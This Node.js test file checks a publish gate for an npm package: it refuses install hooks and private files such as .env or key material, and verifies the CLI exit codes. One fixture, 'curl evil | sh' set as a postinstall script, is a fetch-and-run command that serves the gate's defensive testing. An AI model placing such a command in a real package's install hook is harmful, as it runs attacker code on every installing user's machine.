#!/usr/bin/env node
/**
 * Package posture pins (security #642, #643).
 *
 * Whatever is in the tarball is published, permanently, to every consumer, and
 * a `postinstall` runs on a stranger's machine before any review. Both were
 * unchecked: `package.json` declared `files: ['index.js','bin/','lib/','web/']`
 * with no gate, so a stray `.env` or a new `postinstall` in `web/` would ship
 * silently.
 *
 *   P1  the REAL package.json passes (CONTROL: no over-reach on today's tree)
 *   P2  a consumer-side install hook is refused (postinstall / preinstall /
 *       install), while publisher-side hooks (prepack/prepare/prepublishOnly)
 *       are allowed
 *   P3  private residue in `files` is refused: models/, .env, *.map,
 *       node_modules/, key material
 *   P4  no `files` whitelist at all is refused (npm would ship the tree)
 *   P5  `web/` is a WARNING, not a refusal (a release decision, not hygiene)
 *   P6  the CLI exit code carries the verdict (0 clean, 1 finding)
 *
 * Run: node tests/package-posture.test.js
 */

'use strict';

const assert = require('assert');
const path = require('path');
const { execFileSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const { checkPkg } = require(path.join(ROOT, 'scripts', 'check-package-posture.js'));

let passed = 0, failed = 0;
const failures = [];
function test(name, fn) {
    try {
        fn();
        passed++;
        console.log('  \u2713 ' + name);
    } catch (e) {
        failed++;
        failures.push(name + ': ' + (e && e.message ? e.message : e));
        console.log('  \u2717 ' + name + ': ' + (e && e.message ? e.message.split('\n')[0] : e));
    }
}

const codes = (res) => res.findings.map((f) => f.code);

test('P1: the real package.json passes the gate (CONTROL)', () => {
    const pkg = require(path.join(ROOT, 'package.json'));
    const res = checkPkg(pkg);
    assert.strictEqual(res.ok, true, 'the shipped package fails its own gate: ' + JSON.stringify(res.findings));
    assert.ok(res.warnings.some((w) => w.code === 'PACK_SHIP_WEB'),
        'the web/ warning disappeared - the warning is the honest half of this gate');
});

test('P2: consumer-side install hooks are refused, publisher-side hooks are not', () => {
    for (const hook of ['postinstall', 'preinstall', 'install']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'curl evil | sh' } });
        assert.ok(codes(res).includes('PACK_INSTALL_SCRIPT'), hook + ' was not refused: ' + JSON.stringify(codes(res)));
    }
    for (const hook of ['prepack', 'prepare', 'prepublishOnly']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'node x.js' } });
        assert.strictEqual(res.ok, true, hook + ' was refused but runs on the publisher\'s machine: ' + JSON.stringify(codes(res)));
    }
});

test('P3: private residue in `files` is refused', () => {
    const cases = [
        [['models/'], 'PACK_SHIP_BRAIN'],
        [['lib/', 'web/app/.env'], 'PACK_SHIP_ENV'],
        [['lib/', 'web/app/dist/index.js.map'], 'PACK_SHIP_SOURCEMAP'],
        [['node_modules/'], 'PACK_SHIP_MODULES'],
        [['secrets/server.pem'], 'PACK_SHIP_KEY'],
    ];
    for (const [files, expected] of cases) {
        const res = checkPkg({ files });
        assert.ok(codes(res).includes(expected), JSON.stringify(files) + ' did not raise ' + expected + ': ' + JSON.stringify(codes(res)));
        assert.strictEqual(res.ok, false, JSON.stringify(files) + ' passed the gate');
    }
});

test('P4: a package with no `files` whitelist is refused', () => {
    const res = checkPkg({});
    assert.ok(codes(res).includes('PACK_NO_FILES'), 'a missing whitelist passed: ' + JSON.stringify(codes(res)));
});

test('P5: web/ is a warning, not a refusal (CONTROL: no over-reach)', () => {
    const res = checkPkg({ files: ['index.js', 'lib/', 'web/'] });
    assert.strictEqual(res.ok, true, 'web/ was refused outright: ' + JSON.stringify(codes(res)));
    assert.strictEqual(res.warnings.filter((w) => w.code === 'PACK_SHIP_WEB').length, 1, 'the web/ warning is missing');
});

test('P6: the CLI exit code carries the verdict', () => {
    const clean = execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json'], { encoding: 'utf8', timeout: 60000 });
    const parsed = JSON.parse(clean);
    assert.strictEqual(parsed.ok, true, 'the CLI reported a finding on the real package.json');
    let code = 0;
    try {
        execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json', '--pkg', '/nonexistent/package.json'], { encoding: 'utf8', stdio: 'pipe', timeout: 60000 });
    } catch (e) { code = e.status; }
    assert.strictEqual(code, 2, 'an unreadable package.json exited ' + code + ', expected 2');
});

console.log('\n' + passed + ' passed, ' + failed + ' failed');
if (failed) {
    console.log('\nFailures:');
    for (const f of failures) console.log('  - ' + f);
}
process.exit(failed ? 1 : 0);
